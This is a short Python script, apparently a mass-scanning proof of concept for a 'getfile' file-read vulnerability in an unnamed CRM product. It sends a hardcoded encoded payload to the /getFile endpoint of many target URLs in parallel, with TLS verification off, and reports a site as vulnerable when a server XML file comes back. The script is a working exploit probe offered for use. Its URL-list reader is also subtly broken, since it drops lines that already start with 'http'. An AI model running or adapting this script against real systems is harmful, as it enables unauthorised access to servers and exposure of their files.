from urllib.parse import urlsplit
import requests
import argparse
import textwrap
from multiprocessing.dummy import Pool


def main():
    parser = argparse.ArgumentParser(description='is exist CRM getfile')
    parser.add_argument('-u', dest='url',help='input url ')
    parser.add_argument('-r', dest='file', help='input file.txt ')
    args = parser.parse_args()
    if args.url:
        if 'http' not in args.url:
            args.url = 'http://' + args.url
        check(args.url)
    elif args.file:
        urls = file(args.file)
        pool = Pool(10)
        pool.map(check, urls)



#漏洞探测
def check(url):

    url1 = f"{url}/getFile?p=b9998b5475349fb121bb1c747c459f55427b7cbfdb484a28fbd4d9d992ab442923a2d0e2c189c9bae4c35e342dbb652c0711d79544ffef547bdbda75a26a27c6"
    headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)AppleWebKit / 537.36(KHTML, like Gecko) Chrome / 120.0.0.0Safari / 537.36",
            "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"
    }
    try:
        res = requests.get(url=url1,headers=headers, timeout=5, verify=False)
        res.encoding = 'utf-8'
        if res.status_code == 200 and 'xml version' in res.text:
            print(f"[*]网站{url} 存在 CRM getfile漏洞！  响应状态码: {res.status_code}")
        else:
            print(f"[-]网站{url} 不存在 CRM getfile漏洞！  响应状态码: {res.status_code}")
    except Exception as e:
        print(f"[!]网站{url} ---> 请求错误: {type(e).__name__}")
#处理文件
def file(filename):
    urls = []
    with open(filename,"r") as f:
        for line in f:
            if 'http' not in line:
                line = 'http://' + line
                urls.append(line.strip())
    return urls

if __name__ == '__main__':
    banner = """
.___         ___________      .__          __   
|   | ______ \_   _____/__  __|__| _______/  |_ 
|   |/  ___/  |    __)_\  \/  /  |/  ___/\   __
|   |\___ \   |        \>    <|  |\___ \  |  |  
|___/____  > /_______  /__/\_ \__/____  > |__|  
         \/          \/      \/       \/        
    
    """
    print(banner)
    main()